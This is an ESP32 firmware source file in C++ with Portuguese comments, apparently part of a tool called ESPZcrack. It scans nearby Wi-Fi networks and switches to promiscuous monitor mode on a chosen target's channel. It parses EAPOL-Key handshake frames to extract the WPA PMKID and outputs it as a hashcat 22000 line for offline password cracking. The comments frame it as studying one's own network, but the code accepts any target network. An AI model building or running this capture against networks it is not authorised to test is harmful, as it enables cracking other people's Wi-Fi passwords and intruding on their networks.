// ESPZcrack (Rede Wi-Fi): varredura de redes e captura de PMKID no modo monitor (promíscuo) do ESP32. Roda nativo:
// o telefone só escolhe o alvo e guarda o hc22000; a quebra é feita no PC/celular (hashcat). Estudo da própria rede.
//
// v1 — captura PASSIVA de PMKID. Põe o ESP no canal do alvo em modo monitor e escuta os quadros EAPOL. Quando um
// aparelho se conecta à rede alvo (conecte o seu para disparar), o ponto de acesso manda a mensagem 1 do handshake,
// que costuma trazer o PMKID (RSN PMKID KDE). Dali sai o hc22000 (formato WPA*01 do hashcat). Enquanto captura, o ESP
// sai do Wi-Fi de casa (redePausar), então o controle é pelo Bluetooth. Sem deauth (injeção exige lib modificada).
//
// A VALIDAR NA BANCADA: a leitura dos quadros 802.11 depende do alvo; testar com uma rede do dono e ajustar.
#include <WiFi.h>
#include <esp_wifi.h>
#include <soc/rtc_cntl_reg.h>
#include <soc/soc.h>

#include <string.h>

#include "sistema.h"

// ---------------------------------------------------------------- estado

enum class Fase : uint8_t { OCIOSO, VARRENDO, CAPTURANDO };
static Fase fase = Fase::OCIOSO;

// Alvo da captura
static uint8_t alvoBssid[6];
static char alvoSsid[CRACK_ESSID_MAX + 1];
static int alvoCanal = 0;

// Resultado da captura (escrito na tarefa do Wi-Fi, lido no loop)
static volatile bool achouPmkid = false;
static uint8_t pmkid[16];
static uint8_t staMac[6];
static volatile uint32_t pacotes = 0;   // todos os quadros de dados do canal (qualquer rede)
static volatile uint32_t doAlvo = 0;    // só os da rede alvo (passaram no filtro de BSSID)
static volatile uint32_t eapols = 0;
static uint32_t capturaDesde = 0;
static uint32_t ultimoProgresso = 0;

void redePausar(bool p);  // rede.cpp: enquanto pausada, o Wi-Fi é só da ferramenta

bool crackOcupado() { return fase != Fase::OCIOSO; }
bool crackCapturando() { return fase == Fase::CAPTURANDO; }

// Último resultado, guardado para reenviar quando um app reconecta (a captura segue mesmo com o BLE caído).
static bool temResultado = false;

void iniciarCrack() {}

// ---------------------------------------------------------------- utilidades

static const char *segTexto(wifi_auth_mode_t m) {
  switch (m) {
    case WIFI_AUTH_OPEN: return "aberta";
    case WIFI_AUTH_WEP: return "WEP";
    case WIFI_AUTH_WPA_PSK: return "WPA";
    case WIFI_AUTH_WPA2_PSK: return "WPA2";
    case WIFI_AUTH_WPA_WPA2_PSK: return "WPA/WPA2";
    case WIFI_AUTH_WPA2_ENTERPRISE: return "WPA2-Enterprise";
    case WIFI_AUTH_WPA3_PSK: return "WPA3";
    case WIFI_AUTH_WPA2_WPA3_PSK: return "WPA2/WPA3";
    default: return "?";
  }
}

static void bssidTexto(const uint8_t *b, char *fora) {
  snprintf(fora, 18, "%02X:%02X:%02X:%02X:%02X:%02X", b[0], b[1], b[2], b[3], b[4], b[5]);
}

static bool parseBssid(const char *s, uint8_t *fora) {
  int v[6];
  if (sscanf(s, "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6) return false;
  for (int i = 0; i < 6; i++) fora[i] = (uint8_t)v[i];
  return true;
}

static void hexDe(const uint8_t *b, int n, char *fora) {
  static const char *d = "0123456789abcdef";
  for (int i = 0; i < n; i++) { fora[i * 2] = d[b[i] >> 4]; fora[i * 2 + 1] = d[b[i] & 0xF]; }
  fora[n * 2] = 0;
}

// ---------------------------------------------------------------- varredura

static void mandarVarredura() {
  int n = WiFi.scanComplete();
  JsonDocument j;
  JsonArray a = j["redes"].to<JsonArray>();
  for (int i = 0; i < n && a.size() < 40; i++) {
    JsonObject o = a.add<JsonObject>();
    String s = WiFi.SSID(i);
    o["ssid"] = s;
    o["oculta"] = s.isEmpty();
    char bt[18];
    bssidTexto(WiFi.BSSID(i), bt);
    o["bssid"] = bt;
    o["canal"] = WiFi.channel(i);
    o["rssi"] = WiFi.RSSI(i);
    o["seguranca"] = segTexto(WiFi.encryptionType(i));
  }
  WiFi.scanDelete();
  evento("crack", "redes", j);
}

// ---------------------------------------------------------------- modo monitor

// Roda na tarefa do Wi-Fi: só olha o quadro, extrai o PMKID e marca. Nada de registrar()/alocar aqui.
static void aoReceber(void *buf, wifi_promiscuous_pkt_type_t tipo) {
  if (fase != Fase::CAPTURANDO || achouPmkid || tipo != WIFI_PKT_DATA) return;
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *p = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 24) return;
  pacotes++;

  // Cabeçalho 802.11: frame control (2) + duration (2) + addr1 (6) + addr2 (6) + addr3 (6) + seq (2) = 24; QoS +2
  bool toDS = p[1] & 0x01;
  bool fromDS = p[1] & 0x02;
  bool qos = (p[0] & 0x8C) == 0x88;  // subtipo QoS Data
  int hdr = 24 + (qos ? 2 : 0);

  const uint8_t *a1 = p + 4, *a2 = p + 10, *a3 = p + 16;
  const uint8_t *bssid, *sta;
  if (fromDS && !toDS) { bssid = a2; sta = a1; }       // AP -> estação (mensagem 1 vem assim)
  else if (!fromDS && toDS) { bssid = a1; sta = a2; }  // estação -> AP
  else { bssid = a3; sta = a1; }
  if (memcmp(bssid, alvoBssid, 6) != 0) return;        // não é da rede alvo
  doAlvo++;

  // LLC/SNAP do EAPOL: AA AA 03 00 00 00 88 8E
  static const uint8_t snap[] = {0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E};
  if (len < hdr + 8 || memcmp(p + hdr, snap, 8) != 0) return;
  eapols++;

  const uint8_t *eapol = p + hdr + 8;             // version(1) type(1) length(2)
  if (len < (int)(eapol - p) + 4 || eapol[1] != 3) return;  // type 3 = EAPOL-Key
  const uint8_t *key = eapol + 4;
  // Campos fixos do EAPOL-Key até o tamanho do key data:
  // descType(1)+keyInfo(2)+keyLen(2)+replay(8)+nonce(32)+iv(16)+rsc(8)+id(8)+mic(16) = 93, depois keyDataLen(2)
  const int POS_KDL = 93;
  if (len < (int)(key - p) + POS_KDL + 2) return;
  int kdl = (key[POS_KDL] << 8) | key[POS_KDL + 1];
  const uint8_t *kd = key + POS_KDL + 2;
  if (len < (int)(kd - p) + kdl) return;

  // Procura o KDE RSN PMKID: DD <tam> 00 0F AC 04 <16 bytes>
  for (int i = 0; i + 22 <= kdl;) {
    if (kd[i] == 0xDD && kd[i + 1] >= 0x14 &&
        kd[i + 2] == 0x00 && kd[i + 3] == 0x0F && kd[i + 4] == 0xAC && kd[i + 5] == 0x04) {
      memcpy(pmkid, kd + i + 6, 16);
      memcpy(staMac, sta, 6);
      achouPmkid = true;
      return;
    }
    if (kd[i] == 0xDD) i += 2 + kd[i + 1];
    else i++;
  }
}

static uint32_t brownoutSalvo = 0;  // detector de queda de tensão, desligado só durante a captura

static void monitorLigar(int canal) {
  // Desassocia SEM desligar o rádio (o 1º arg de disconnect é wifioff: true pararia o esp_wifi e o monitor não
  // receberia nada). O driver já está iniciado em modo STA (rede.cpp). WIFI_PS_NONE = RX contínuo: sem ele, o modem
  // sleep faz o rádio cochilar e perder o handshake (poucos frames num piscar). Isso divide a antena com o BT e pode
  // derrubar o BLE — por isso a captura é resiliente (segue sozinha e guarda o resultado). Volta ao sleep ao desligar.
  //
  // RX contínuo + BLE puxa picos de corrente que disparam o brownout (queda de tensão) e reiniciam a DevKit V1.
  // Desligamos o detector só durante a captura e restauramos no fim (monitorDesligar). A captura é curta e de bancada.
  brownoutSalvo = READ_PERI_REG(RTC_CNTL_BROWN_OUT_REG);
  WRITE_PERI_REG(RTC_CNTL_BROWN_OUT_REG, 0);
  WiFi.disconnect(false, false);
  esp_wifi_set_ps(WIFI_PS_NONE);
  esp_wifi_set_promiscuous(false);
  wifi_promiscuous_filter_t filtro = {};
  filtro.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&filtro);
  esp_wifi_set_promiscuous_rx_cb(&aoReceber);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(canal, WIFI_SECOND_CHAN_NONE);
}

static void monitorDesligar() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  esp_wifi_set_ps(WIFI_PS_MIN_MODEM);  // religa o modem sleep: o BLE volta a dividir a antena de boa
  if (brownoutSalvo) WRITE_PERI_REG(RTC_CNTL_BROWN_OUT_REG, brownoutSalvo);  // religa o detector de queda de tensão
}

// ---------------------------------------------------------------- captura

static void progresso() {
  JsonDocument j;
  j["pacotes"] = pacotes;
  j["doAlvo"] = doAlvo;
  j["eapol"] = eapols;
  j["segundos"] = (millis() - capturaDesde) / 1000;
  j["rodando"] = true;
  evento("crack", "progresso", j);
}

static void terminar() {
  monitorDesligar();
  fase = Fase::OCIOSO;
  redePausar(false);  // a rede volta a cuidar do Wi-Fi de casa
}

// Monta os dados do resultado a partir do estado atual (que persiste depois de terminar a captura). Usado tanto no
// fim da captura quanto para reenviar a quem reconecta.
static void montarResultado(JsonDocument &j) {
  j["capturou"] = achouPmkid;
  if (achouPmkid) {
    char ph[33], ah[13], sh[13], eh[CRACK_ESSID_MAX * 2 + 1];
    hexDe(pmkid, 16, ph);
    hexDe(alvoBssid, 6, ah);
    hexDe(staMac, 6, sh);
    hexDe((const uint8_t *)alvoSsid, strlen(alvoSsid), eh);
    // hashcat 22000, categoria 01 (PMKID): WPA*01*<pmkid>*<ap>*<sta>*<essid>***
    j["tipo"] = "pmkid";
    j["hc22000"] = String("WPA*01*") + ph + "*" + ah + "*" + sh + "*" + eh + "***";
    j["rede"] = alvoSsid;
  }
  j["pacotes"] = pacotes;
  j["doAlvo"] = doAlvo;
  j["eapol"] = eapols;
}

static void resultado() {
  JsonDocument j;
  montarResultado(j);
  evento("crack", "resultado", j);
  registrar("ESPZcrack: %s (%lu pacotes, %lu do alvo, %lu EAPOL)", achouPmkid ? "PMKID capturado" : "nada capturado",
            (unsigned long)pacotes, (unsigned long)doAlvo, (unsigned long)eapols);
  temResultado = true;  // reenvia a quem reconectar (o BLE pode ter caído durante a captura)
  terminar();
}

// Chamado quando um app entra: se a captura terminou enquanto ninguém olhava, reentrega o resultado.
void crackReenviar() {
  if (!temResultado) return;
  JsonDocument j;
  montarResultado(j);
  evento("crack", "resultado", j);
}

// Ninguém conectado: nada de captura rodando sem alguém olhando.
void pararCrack() {
  if (fase == Fase::OCIOSO) return;
  if (fase == Fase::VARRENDO) WiFi.scanDelete();
  else registrar("ESPZcrack interrompido");
  terminar();
}

// ---------------------------------------------------------------- chamadas

bool chamarCrack(const char *fn, Args a, JsonVariant valor, String &erro) {
  if (!strcmp(fn, "scan")) {
    if (fase != Fase::OCIOSO) return erro = "O ESPZcrack já está em uso", false;
    redePausar(true);
    fase = Fase::VARRENDO;
    if (WiFi.scanNetworks(true, true) != WIFI_SCAN_RUNNING) {
      fase = Fase::OCIOSO;
      redePausar(false);
      return erro = "A varredura não começou; tente de novo", false;
    }
    valor["ok"] = true;
    return true;
  }
  if (!strcmp(fn, "capturar")) {
    if (fase != Fase::OCIOSO) return erro = "O ESPZcrack já está em uso", false;
    const char *ssid = a[0] | "";
    const char *bssid = a[1] | "";
    int canal = a[2] | 0;
    if (!ssid[0] || strlen(ssid) > CRACK_ESSID_MAX) return erro = "Rede inválida", false;
    if (!parseBssid(bssid, alvoBssid)) return erro = "BSSID inválido", false;
    if (canal < 1 || canal > 14) return erro = "Canal inválido", false;
    strlcpy(alvoSsid, ssid, sizeof alvoSsid);
    alvoCanal = canal;
    achouPmkid = false;
    temResultado = false;
    pacotes = doAlvo = eapols = 0;
    capturaDesde = ultimoProgresso = millis();
    redePausar(true);
    fase = Fase::CAPTURANDO;
    monitorLigar(canal);
    registrar("ESPZcrack capturando em %s (canal %d)", ssid, canal);
    progresso();
    valor["ok"] = true;
    return true;
  }
  if (!strcmp(fn, "parar")) {
    if (fase == Fase::OCIOSO) return erro = "Nada para parar", false;
    registrar("ESPZcrack parado");
    terminar();
    valor["ok"] = true;
    return true;
  }
  return erro = String("crack.") + fn + " não existe", false;
}

// ---------------------------------------------------------------- laço

void cuidarCrack() {
  if (fase == Fase::VARRENDO) {
    if (WiFi.scanComplete() == WIFI_SCAN_RUNNING) return;
    mandarVarredura();
    fase = Fase::OCIOSO;
    redePausar(false);
  } else if (fase == Fase::CAPTURANDO) {
    if (achouPmkid) return resultado();
    if ((millis() - capturaDesde) / 1000 >= CRACK_CAPTURA_MAX_S) return resultado();
    if (millis() - ultimoProgresso > 1000) { ultimoProgresso = millis(); progresso(); }
  }
}
